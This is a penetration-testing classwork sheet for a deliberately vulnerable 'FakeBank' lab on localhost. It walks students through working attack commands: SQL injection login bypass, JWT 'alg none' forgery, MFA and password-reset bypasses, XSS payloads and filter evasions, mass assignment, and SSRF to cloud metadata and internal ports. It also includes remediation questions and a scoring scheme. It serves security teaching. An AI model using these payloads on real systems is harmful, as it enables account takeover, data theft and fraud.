# 🏦 FakeBank Penetration Testing — Student Classwork

## ⚠️ IMPORTANT: LEGAL & ETHICAL NOTICE
> **You are ONLY authorized to test the FakeBank lab at `http://localhost:3000`.**
> Never use these techniques on any system without explicit written permission.
> Unauthorized access to computer systems is a **criminal offense**.

---

## 📋 How to Use This Sheet
- The lab is running at **http://localhost:3000**
- You need: **Browser DevTools** (F12), **curl** (Terminal), or **Burp Suite / OWASP ZAP**
- For each exercise: Perform the attack, take a screenshot of the result, and write down:
  1. What you did (the steps)
  2. What data you found
  3. Why this is dangerous in a real application
  4. How a developer should fix it

---

# MODULE 1: RECONNAISSANCE (OWASP WSTG-INFO)
**Objective:** Discover as much about the target as possible WITHOUT logging in.

### Exercise 1.1 — Information Gathering from HTTP Headers
**Difficulty:** ⭐ Easy | **OWASP:** WSTG-INFO-08 | **Points:** 5

Open your browser DevTools (F12 → Network tab). Visit `http://localhost:3000/` and inspect the **Response Headers**.

**Questions:**
1. What web framework is the server running? What version?
2. What custom headers does the server expose?
3. What hidden URL is leaked in the headers?
4. List ALL security headers that are **missing** from the response.

---

### Exercise 1.2 — Discovering Hidden Paths
**Difficulty:** ⭐ Easy | **OWASP:** WSTG-CONF-05 | **Points:** 5

Check these common files that should not be publicly accessible:
- `http://localhost:3000/robots.txt`
- `http://localhost:3000/sitemap.xml`
- `http://localhost:3000/.git/config`

**Questions:**
1. List every **Disallowed** path from `robots.txt`.
2. What pages are listed in the sitemap that aren't in the main navigation?
3. What credentials did you find in the `.git/config` file?
4. What is the GitHub repository URL for this application?

---

### Exercise 1.3 — Source Code Analysis
**Difficulty:** ⭐ Easy | **OWASP:** WSTG-INFO-05 | **Points:** 5

View the HTML source code of the following pages (Right-click → View Page Source):
- Homepage (`/`)
- Login page (`/login`)

**Questions:**
1. What sensitive information is hidden in HTML comments?
2. What test credentials can you find?
3. What debug endpoint is mentioned?
4. What JavaScript functions are exposed in the browser console?

---

### Exercise 1.4 — API Endpoint Discovery
**Difficulty:** ⭐⭐ Medium | **OWASP:** WSTG-CONF-06 | **Points:** 10

Use curl or your browser to access `http://localhost:3000/api/v1/debug`.

**Questions:**
1. What database connection string is exposed? Write the full URL.
2. What is the JWT secret key?
3. List ALL API endpoints you discovered from the debug page.
4. What AWS access key is exposed?

---

# MODULE 2: IDOR — INSECURE DIRECT OBJECT REFERENCE (OWASP A01)
**Objective:** Access other users' private data by manipulating IDs.

### Exercise 2.1 — User Data Enumeration
**Difficulty:** ⭐⭐ Medium | **OWASP:** WSTG-ATHZ-04 | **Points:** 10

You are logged in as user ID 4 (test/test). Using curl or your browser:

**Tasks:**
1. Access the profile of user ID 1. What is their password and role?
   ```
   Endpoint to test: GET /api/v1/users/1
   ```
2. Access the profile of user ID 2. What is their email and balance?
3. How many total users exist in the system? (Hint: try `/api/v1/users`)
4. Find a user with the role "manager". What is their username?

---

### Exercise 2.2 — Reading Other Users' Private Messages
**Difficulty:** ⭐⭐ Medium | **OWASP:** WSTG-ATHZ-04 | **Points:** 10

**Tasks:**
1. Read all messages belonging to user ID 2.
   ```
   curl http://localhost:3000/api/v1/messages/2
   ```
2. What **sensitive personal information** (PII) is exposed in message ID 1?
3. Read message ID 3. What confidential banking information does it contain?
4. Read messages for user ID 5 (the manager). What internal API key is exposed?

---

### Exercise 2.3 — Financial Data Access
**Difficulty:** ⭐⭐ Medium | **OWASP:** WSTG-ATHZ-04 | **Points:** 10

**Tasks:**
1. Check the balance of every user (IDs 1 through 7). Which user has the most money?
2. View ALL transactions in the system without authentication.
   ```
   curl http://localhost:3000/api/v1/transactions
   ```
3. Access ALL support tickets. What sensitive information do they contain?
   ```
   curl http://localhost:3000/api/v1/support/all-tickets
   ```
4. **Write a short paragraph:** Explain why IDOR is classified as **Broken Access Control** and what a developer should check before returning data.

---

# MODULE 3: AUTHENTICATION ATTACKS (OWASP A07)
**Objective:** Find weaknesses in how the application verifies identity.

### Exercise 3.1 — Username Enumeration
**Difficulty:** ⭐⭐ Medium | **OWASP:** WSTG-ATHN-03 | **Points:** 10

Try logging in with these combinations and note the **exact error message** for each:

| Username | Password | Error Message |
|----------|----------|---------------|
| admin | wrongpass | ? |
| nonexistent_user | anything | ? |
| john_doe | wrongpass | ? |
| nobody | test | ? |

**Questions:**
1. How are the error messages **different** for valid vs. invalid usernames?
2. Why is this a security problem?
3. What should the error message say instead to prevent enumeration?
4. How could an attacker use this to build a list of valid usernames?

---

### Exercise 3.2 — SQL Injection on Login
**Difficulty:** ⭐⭐ Medium | **OWASP:** WSTG-INPV-05 | **Points:** 10

**Task:** Try logging in with this username:
```
Username: ' OR '1'='1
Password: anything
```

Use curl:
```bash
curl -X POST http://localhost:3000/api/v1/login \
  -H "Content-Type: application/json" \
  -d '{"username": "'\'' OR '\''1'\''='\''1", "password": "anything"}'
```

**Questions:**
1. Did the login succeed? What user account did you gain access to?
2. What token did you receive?
3. What role does the compromised account have?
4. In a real application with a SQL database, what query would this attack manipulate?

---

### Exercise 3.3 — MFA Bypass
**Difficulty:** ⭐⭐⭐ Hard | **OWASP:** WSTG-ATHN-09 | **Points:** 15

User `john_doe` has MFA enabled. Log in with `john_doe / password123`.

**Tasks:**
1. Log in and note that `mfa_required: true` is in the response. But also note what **else** is in the response. Is the JWT token already provided?
2. Try using that JWT token to access `/api/v1/jwt/admin-data` WITHOUT completing MFA. Does it work?
3. Try bypassing MFA by sending the universal code `000000`:
   ```bash
   curl -X POST http://localhost:3000/api/v1/verify-mfa \
     -H "Content-Type: application/json" \
     -d '{"userId": 2, "code": "000000"}'
   ```
4. **Write:** Explain two things wrong with this MFA implementation.

---

### Exercise 3.4 — Password Reset Exploitation
**Difficulty:** ⭐⭐⭐ Hard | **OWASP:** WSTG-ATHN-06 | **Points:** 15

**Tasks:**
1. Request a password reset for `admin@fakebank.com`:
   ```bash
   curl -X POST http://localhost:3000/api/v1/forgot-password \
     -H "Content-Type: application/json" \
     -d '{"email": "admin@fakebank.com"}'
   ```
2. What is wrong with the response? (Hint: look at `debug_token`)
3. Use the token to reset the admin password to `hacked123`:
   ```bash
   curl -X POST http://localhost:3000/api/v1/reset-password \
     -H "Content-Type: application/json" \
     -d '{"token": "<YOUR_TOKEN>", "newPassword": "hacked123"}'
   ```
4. Try using the **same token** again to reset the password a second time. Does it still work? Why is this a problem?
5. Decode the reset token (it's Base64). What pattern do you see? Could you predict other users' tokens?

---

### Exercise 3.5 — Disabled Account Login
**Difficulty:** ⭐⭐ Medium | **OWASP:** WSTG-ATHN-04 | **Points:** 5

**Task:** User `disabled_user` (password: `disabled`) has `account_status: disabled`. 
1. Try logging in with those credentials. Does the login succeed?
2. Why is this a critical vulnerability?

---

# MODULE 4: JWT TOKEN MANIPULATION (OWASP A08)
**Objective:** Forge and manipulate JSON Web Tokens to escalate privileges.

### Exercise 4.1 — JWT Decoding
**Difficulty:** ⭐⭐ Medium | **OWASP:** WSTG-SESS-01 | **Points:** 10

**Tasks:**
1. Generate a JWT token for user `test/test`:
   ```bash
   curl -X POST http://localhost:3000/api/v1/jwt/generate \
     -H "Content-Type: application/json" \
     -d '{"username": "test", "password": "test"}'
   ```
2. Copy the token. It has three parts separated by dots. Take the **middle part** (the payload) and decode it using Base64:
   ```bash
   echo "<MIDDLE_PART>" | base64 -d
   ```
3. What fields are in the payload? What is the `role` value?
4. What is the algorithm specified in the header (first part)?

---

### Exercise 4.2 — The "Algorithm None" Attack ⚡
**Difficulty:** ⭐⭐⭐ Hard | **OWASP:** WSTG-SESS-01 | **Points:** 20

This is a real-world attack. You will forge a JWT token to become admin.

**Step-by-step:**
1. Create a new JWT header with algorithm set to `none`:
   ```bash
   echo -n '{"alg":"none","typ":"JWT"}' | base64 | tr -d '=' | tr '+/' '-_'
   ```
2. Create a payload claiming you are admin:
   ```bash
   echo -n '{"userId":1,"username":"admin","role":"admin"}' | base64 | tr -d '=' | tr '+/' '-_'
   ```
3. Combine them as: `<header>.<payload>.` (note the empty signature — just a trailing dot)
4. Send this forged token to the admin endpoint:
   ```bash
   curl http://localhost:3000/api/v1/jwt/admin-data \
     -H "Authorization: <YOUR_FORGED_TOKEN>"
   ```
5. Did you gain admin access? What secret data was returned?
6. Verify your forged token using the verify endpoint:
   ```bash
   curl -X POST http://localhost:3000/api/v1/jwt/verify \
     -H "Content-Type: application/json" \
     -d '{"token": "<YOUR_FORGED_TOKEN>"}'
   ```

**Write:** Why is accepting `alg: none` dangerous? What should the server do instead?

---

### Exercise 4.3 — JWT Role Tampering with Known Secret
**Difficulty:** ⭐⭐⭐ Hard | **OWASP:** WSTG-SESS-01 | **Points:** 15

You discovered the JWT secret key is `super-secret-jwt-key-12345` (from the debug endpoint).

**Task:** Using Node.js or an online tool like [jwt.io](https://jwt.io):
1. Take a valid token for user `test`
2. Change the `role` field from `user` to `admin`
3. Re-sign the token with the known secret
4. Use the forged token to delete a user:
   ```bash
   curl -X DELETE http://localhost:3000/api/v1/admin/users/4 \
     -H "Authorization: <YOUR_FORGED_ADMIN_TOKEN>"
   ```

---

# MODULE 5: BUSINESS LOGIC FLAWS (OWASP A04)
**Objective:** Exploit flaws in the application's business rules.

### Exercise 5.1 — Negative Quantity Attack
**Difficulty:** ⭐⭐ Medium | **OWASP:** WSTG-BUSL-01 | **Points:** 10

**Tasks:**
1. Add a product to the cart with a **negative quantity**:
   ```bash
   curl -X POST http://localhost:3000/api/v1/cart/add \
     -H "Content-Type: application/json" \
     -d '{"userId": "4", "productId": 1, "quantity": -5}'
   ```
2. What is the cart total? Is it negative?
3. Now checkout:
   ```bash
   curl -X POST http://localhost:3000/api/v1/checkout \
     -H "Content-Type: application/json" \
     -d '{"userId": "4"}'
   ```
4. Check your balance after checkout. Did it increase?
   ```bash
   curl http://localhost:3000/api/v1/balance/4
   ```
5. **Write:** How should the server validate quantity values?

---

### Exercise 5.2 — Coupon Abuse
**Difficulty:** ⭐⭐ Medium | **OWASP:** WSTG-BUSL-02 | **Points:** 10

**Tasks:**
1. First, add a product to cart normally:
   ```bash
   curl -X POST http://localhost:3000/api/v1/cart/add \
     -H "Content-Type: application/json" \
     -d '{"userId": "4", "productId": 3, "quantity": 1}'
   ```
2. Apply coupon `WELCOME50` three times in a row:
   ```bash
   curl -X POST http://localhost:3000/api/v1/cart/apply-coupon \
     -H "Content-Type: application/json" \
     -d '{"userId": "4", "couponCode": "WELCOME50"}'
   ```
   Run this command three times. What happens to the total each time?
3. Try the **expired** coupon `EXPIRED01`. Does it still work?
4. **Write:** List 3 checks the server should perform before applying a coupon.

---

### Exercise 5.3 — Skipping Payment
**Difficulty:** ⭐⭐ Medium | **OWASP:** WSTG-BUSL-03 | **Points:** 10

**Tasks:**
1. Add a product to cart, then checkout with `skipPayment: true`:
   ```bash
   curl -X POST http://localhost:3000/api/v1/cart/add \
     -H "Content-Type: application/json" \
     -d '{"userId": "4", "productId": 2, "quantity": 1}'
   
   curl -X POST http://localhost:3000/api/v1/checkout \
     -H "Content-Type: application/json" \
     -d '{"userId": "4", "skipPayment": true}'
   ```
2. Was the order completed even though you didn't pay?
3. **Write:** Why should the server never trust client-side parameters for payment status?

---

### Exercise 5.4 — Negative Transfer Attack
**Difficulty:** ⭐⭐⭐ Hard | **OWASP:** WSTG-BUSL-01 | **Points:** 15

**Tasks:**
1. Check the balance of user 4 (test) and user 2 (john_doe).
2. Transfer a **negative amount** from user 4 to user 2:
   ```bash
   curl -X POST http://localhost:3000/api/v1/transfer \
     -H "Content-Type: application/json" \
     -d '{"fromUserId": 4, "toUserId": 2, "amount": -500}'
   ```
3. Check both balances again. What happened?
4. **Write:** Explain how a negative transfer effectively reverses the direction of money flow.

---

# MODULE 6: XSS & INPUT VALIDATION BYPASS (OWASP A03)
**Objective:** Inject code and bypass security filters.

### Exercise 6.1 — Reflected XSS
**Difficulty:** ⭐⭐ Medium | **OWASP:** WSTG-INPV-01 | **Points:** 10

**Tasks:**
1. Visit this URL in your browser:
   ```
   http://localhost:3000/api/v1/render-search?q=<script>alert('XSS')</script>
   ```
2. Did the script execute? Check the page source to see if your input was rendered.
3. Now try with the API search:
   ```bash
   curl "http://localhost:3000/api/v1/search?q=<img src=x onerror=alert(1)>"
   ```
4. Look at the `html_preview` field in the response. Is your payload reflected?

---

### Exercise 6.2 — Stored XSS via Comments
**Difficulty:** ⭐⭐ Medium | **OWASP:** WSTG-INPV-02 | **Points:** 10

**Tasks:**
1. Post a comment with an XSS payload:
   ```bash
   curl -X POST http://localhost:3000/api/v1/comments \
     -H "Content-Type: application/json" \
     -d '{"name": "Hacker", "comment": "<img src=x onerror=alert(document.cookie)>"}'
   ```
2. Retrieve all comments:
   ```bash
   curl http://localhost:3000/api/v1/comments
   ```
3. Is the payload stored exactly as you sent it? If a page renders this comment, what would happen?
4. **Write:** What is the difference between Reflected and Stored XSS? Which is more dangerous and why?

---

### Exercise 6.3 — Input Validation Bypass with Encoding
**Difficulty:** ⭐⭐⭐ Hard | **OWASP:** WSTG-INPV-07 | **Points:** 15

The server has a blacklist filter. Test it:

**Tasks:**
1. Try the blocked input:
   ```bash
   curl -X POST http://localhost:3000/api/v1/validate-input \
     -H "Content-Type: application/json" \
     -d '{"input": "<script>alert(1)</script>"}'
   ```
   This should be **blocked**. Note the filter rule.

2. Now try these bypasses one by one. Which ones pass the filter?

   a) **Case variation:**
   ```bash
   curl -X POST http://localhost:3000/api/v1/validate-input \
     -H "Content-Type: application/json" \
     -d '{"input": "<ScRiPt>alert(1)</ScRiPt>"}'
   ```

   b) **Alternative tag:**
   ```bash
   curl -X POST http://localhost:3000/api/v1/validate-input \
     -H "Content-Type: application/json" \
     -d '{"input": "<img src=x oNeRrOr=confirm(1)>"}'
   ```

   c) **SVG tag:**
   ```bash
   curl -X POST http://localhost:3000/api/v1/validate-input \
     -H "Content-Type: application/json" \
     -d '{"input": "<svg onmouseover=prompt(1)>"}'
   ```

   d) **Event handler not in blacklist:**
   ```bash
   curl -X POST http://localhost:3000/api/v1/validate-input \
     -H "Content-Type: application/json" \
     -d '{"input": "<body onfocus=confirm(1)>"}'
   ```

3. For each bypass that worked, explain **why** the filter missed it.
4. **Write:** Why are blacklists a bad approach to input validation? What should be used instead?

---

### Exercise 6.4 — Stored XSS via Profile Bio
**Difficulty:** ⭐⭐⭐ Hard | **OWASP:** WSTG-INPV-02 | **Points:** 10

**Tasks:**
1. Update a user's bio with an XSS payload:
   ```bash
   curl -X PUT http://localhost:3000/api/v1/users/4/profile \
     -H "Content-Type: application/json" \
     -d '{"bio": "<img src=x onerror=alert(document.domain)>"}'
   ```
2. Now fetch that user's profile to confirm the payload is stored:
   ```bash
   curl http://localhost:3000/api/v1/users/4
   ```
3. **Write:** In a real app, when would this payload execute?

---

# MODULE 7: API SECURITY & MASS ASSIGNMENT (OWASP A04/A08)
**Objective:** Exploit API design flaws and unauthorized field manipulation.

### Exercise 7.1 — Mass Assignment on Registration
**Difficulty:** ⭐⭐⭐ Hard | **OWASP:** WSTG-BUSL-02 | **Points:** 15

**Tasks:**
1. Register a new account with **hidden fields** to make yourself admin with money:
   ```bash
   curl -X POST http://localhost:3000/api/v1/register \
     -H "Content-Type: application/json" \
     -d '{
       "username": "yourname",
       "password": "pass123",
       "email": "you@test.com",
       "role": "admin",
       "balance": 999999
     }'
   ```
2. Did the server accept the `role` and `balance` fields? What role were you assigned?
3. Use your new account to access manager reports:
   ```bash
   # First login to get a token
   curl -X POST http://localhost:3000/api/v1/login \
     -H "Content-Type: application/json" \
     -d '{"username": "yourname", "password": "pass123"}'
   ```
4. **Write:** What is Mass Assignment? How should the server handle registration to prevent it?

---

### Exercise 7.2 — Mass Assignment on Profile Update
**Difficulty:** ⭐⭐⭐ Hard | **OWASP:** WSTG-BUSL-02 | **Points:** 15

**Tasks:**
1. As the `test` user (ID 4), try to update your profile to change your role and balance:
   ```bash
   curl -X PUT http://localhost:3000/api/v1/users/4/profile \
     -H "Content-Type: application/json" \
     -d '{"bio": "Normal update", "role": "admin", "balance": 500000}'
   ```
2. Verify the change:
   ```bash
   curl http://localhost:3000/api/v1/users/4
   ```
3. Did your role change to admin? Did your balance change?
4. **Write:** List the fields that should be updatable by the user vs. fields that should ONLY be changed by an admin.

---

### Exercise 7.3 — Data Export Without Authentication
**Difficulty:** ⭐⭐ Medium | **OWASP:** WSTG-ATHZ-02 | **Points:** 10

**Tasks:**
1. Access the bulk data export:
   ```bash
   curl http://localhost:3000/api/v1/export/users
   ```
2. What sensitive data is exposed?
3. Is authentication required?
4. **Write:** List 3 security controls that should be on a data export endpoint.

---

### Exercise 7.4 — Privilege Escalation via Role Change API
**Difficulty:** ⭐⭐⭐ Hard | **OWASP:** WSTG-ATHZ-02 | **Points:** 15

**Tasks:**
1. Change a regular user's role to admin **without any authentication**:
   ```bash
   curl -X PUT http://localhost:3000/api/v1/admin/users/4/role \
     -H "Content-Type: application/json" \
     -d '{"role": "admin"}'
   ```
2. Verify the user is now admin:
   ```bash
   curl http://localhost:3000/api/v1/users/4
   ```
3. **Write:** What are the TWO types of privilege escalation (horizontal and vertical)? Give an example of each from this lab.

---

# MODULE 8: SESSION MANAGEMENT (OWASP A07)
**Objective:** Attack how the application manages user sessions.

### Exercise 8.1 — Session Analysis
**Difficulty:** ⭐⭐ Medium | **OWASP:** WSTG-SESS-01 | **Points:** 10

**Tasks:**
1. Create a session:
   ```bash
   curl -X POST http://localhost:3000/api/v1/session/create \
     -H "Content-Type: application/json" \
     -d '{"username": "test", "password": "test"}'
   ```
2. Note the session ID format. What pattern do you see?
3. List ALL active sessions:
   ```bash
   curl http://localhost:3000/api/v1/session/list
   ```
4. Can you see other users' sessions? Why is this dangerous?

---

### Exercise 8.2 — Session Invalidation Failure
**Difficulty:** ⭐⭐⭐ Hard | **OWASP:** WSTG-SESS-06 | **Points:** 15

**Tasks:**
1. Create a session and note the session ID.
2. "Logout" with that session:
   ```bash
   curl -X POST http://localhost:3000/api/v1/session/logout \
     -H "Content-Type: application/json" \
     -d '{"sessionId": "<YOUR_SESSION_ID>"}'
   ```
3. Now try to use the session AFTER logout:
   ```bash
   curl "http://localhost:3000/api/v1/session/check?sessionId=<YOUR_SESSION_ID>"
   ```
4. Is the session still valid? What does the `loggedOut` flag mean vs. actually deleting the session?
5. **Write:** What should happen to a session on the server when a user logs out?

---

### Exercise 8.3 — Session Fixation
**Difficulty:** ⭐⭐⭐ Hard | **OWASP:** WSTG-SESS-03 | **Points:** 15

**Tasks:**
1. Pre-create a session with an ID you choose:
   ```bash
   curl "http://localhost:3000/api/v1/session/fixate?sessionId=my-evil-session-123"
   ```
2. If a victim were to log in using this pre-set session, the attacker would inherit their authentication.
3. **Write:** Explain the Session Fixation attack in your own words. How should a server prevent it?

---

# MODULE 9: SSRF — SERVER-SIDE REQUEST FORGERY (OWASP A10)
**Objective:** Make the server access internal resources on your behalf.

### Exercise 9.1 — Accessing Internal Admin API
**Difficulty:** ⭐⭐⭐ Hard | **OWASP:** WSTG-INPV-19 | **Points:** 15

**Tasks:**
1. Use the URL fetch feature to access an internal endpoint:
   ```bash
   curl -X POST http://localhost:3000/api/v1/fetch-url \
     -H "Content-Type: application/json" \
     -d '{"url": "http://localhost:3000/api/internal/admin"}'
   ```
2. What internal data was returned?
3. Try accessing internal backup credentials:
   ```bash
   curl -X POST http://localhost:3000/api/v1/fetch-url \
     -H "Content-Type: application/json" \
     -d '{"url": "http://localhost:3000/api/internal/backup"}'
   ```
4. What credentials were exposed?

---

### Exercise 9.2 — Cloud Metadata Attack
**Difficulty:** ⭐⭐⭐ Hard | **OWASP:** WSTG-INPV-19 | **Points:** 15

**Tasks:**
1. Try to access the AWS metadata service:
   ```bash
   curl -X POST http://localhost:3000/api/v1/fetch-url \
     -H "Content-Type: application/json" \
     -d '{"url": "http://169.254.169.254/latest/meta-data"}'
   ```
2. What AWS credentials were returned?
3. **Write:** Explain what the AWS metadata endpoint (169.254.169.254) is and why SSRF to this endpoint is considered **critical** severity. What could an attacker do with the returned credentials?

---

### Exercise 9.3 — Internal Port Scanning
**Difficulty:** ⭐⭐⭐ Hard | **OWASP:** WSTG-INPV-19 | **Points:** 10

**Tasks:**
1. Use SSRF to scan common internal ports:
   ```bash
   curl -X POST http://localhost:3000/api/v1/fetch-url \
     -H "Content-Type: application/json" \
     -d '{"url": "http://localhost:5432"}'
   ```
2. Try ports: `5432` (PostgreSQL), `6379` (Redis), `27017` (MongoDB)
3. Which services were detected as running?
4. **Write:** How could an attacker use SSRF for internal network reconnaissance?

---

# MODULE 10: CRYPTOGRAPHIC MISUSE (OWASP A02)
**Objective:** Identify weak cryptographic implementations.

### Exercise 10.1 — Weak Hashing
**Difficulty:** ⭐⭐ Medium | **OWASP:** WSTG-CRYP-04 | **Points:** 10

**Tasks:**
1. Hash the password "admin123" using the crypto endpoint:
   ```bash
   curl -X POST http://localhost:3000/api/v1/crypto/hash \
     -H "Content-Type: application/json" \
     -d '{"password": "admin123"}'
   ```
2. Copy the MD5 hash. Google it or look it up on [CrackStation](https://crackstation.net/). Can you reverse it?
3. **Write:** Why is MD5 not suitable for password storage? Name 3 algorithms that should be used instead.

---

### Exercise 10.2 — Hardcoded Secrets
**Difficulty:** ⭐⭐ Medium | **OWASP:** WSTG-CRYP-01 | **Points:** 10

**Tasks:**
1. Access the crypto secrets endpoint:
   ```bash
   curl http://localhost:3000/api/v1/crypto/secrets
   ```
2. What encryption algorithm is used? What is the key?
3. What is wrong with the Initialization Vector (IV)?
4. If you have the key and IV, can you decrypt the data? Why is this a critical finding?

---

### Exercise 10.3 — Missing Security Headers
**Difficulty:** ⭐⭐ Medium | **OWASP:** WSTG-CRYP-03 | **Points:** 10

**Tasks:**
1. Check transport security:
   ```bash
   curl http://localhost:3000/api/v1/crypto/check-transport
   ```
2. List every missing security header and explain what attack each one prevents.
3. Is the application running over HTTP or HTTPS? Why does this matter?

---

# MODULE 11: PROFESSIONAL PENTEST REPORT (PTES Phase 7)
**Objective:** Document your findings like a professional.

### Exercise 11.1 — Write a Professional Finding
**Difficulty:** ⭐⭐⭐ Hard | **Points:** 20

Choose your **most critical finding** from any module above. Write it up using this format:

```
FINDING TITLE: [e.g., "Insecure Direct Object Reference in User Profile API"]

SEVERITY: [Critical / High / Medium / Low / Informational]

OWASP CATEGORY: [e.g., A01:2021 — Broken Access Control]

DESCRIPTION:
[2-3 sentences explaining what the vulnerability is]

IMPACT:
[What could an attacker do with this? What data is at risk?]

STEPS TO REPRODUCE:
1. [Step 1]
2. [Step 2]
3. [Step 3]

EVIDENCE:
[Paste the curl command and the response you received]

REMEDIATION:
[How should the developer fix this? Be specific with code-level advice.]
```

---

### Exercise 11.2 — Executive Summary
**Difficulty:** ⭐⭐⭐ Hard | **Points:** 20

Write a one-page **Executive Summary** as if you were presenting to FakeBank's CEO. Include:
1. Overall security posture (1-2 sentences)
2. Total number of vulnerabilities found per severity
3. The top 3 most critical risks to the business
4. A prioritized list of what to fix first
5. No technical jargon — write it so a non-technical executive can understand

---

# 📊 SCORING

| Module | Max Points |
|--------|-----------|
| 1. Reconnaissance (4 exercises) | 25 |
| 2. IDOR (3 exercises) | 30 |
| 3. Authentication (5 exercises) | 55 |
| 4. JWT Manipulation (3 exercises) | 45 |
| 5. Business Logic (4 exercises) | 45 |
| 6. XSS & Input Validation (4 exercises) | 45 |
| 7. API Security (4 exercises) | 55 |
| 8. Session Management (3 exercises) | 40 |
| 9. SSRF (3 exercises) | 40 |
| 10. Cryptography (3 exercises) | 30 |
| 11. Reporting (2 exercises) | 40 |
| **TOTAL** | **450** |

### Grade Scale:
| Score | Grade | Title |
|-------|-------|-------|
| 400-450 | A+ | 🏆 Elite Pentester |
| 350-399 | A | 🔴 Red Team Operator |
| 300-349 | B | 🟠 Security Analyst |
| 250-299 | C | 🟡 Junior Tester |
| 200-249 | D | 🟢 Apprentice |
| Below 200 | F | 📚 Keep Studying |

---

**⏰ Time Limit:** 3 hours for all modules, OR assigned per module by instructor.

**📝 Submission:** For each exercise, submit:
1. The curl command(s) you used
2. The server response (screenshot or copy-paste)
3. Your written answers to all questions
4. Your professional report (Module 11)

---
*FakeBank Penetration Testing Lab — For Educational Purposes Only*
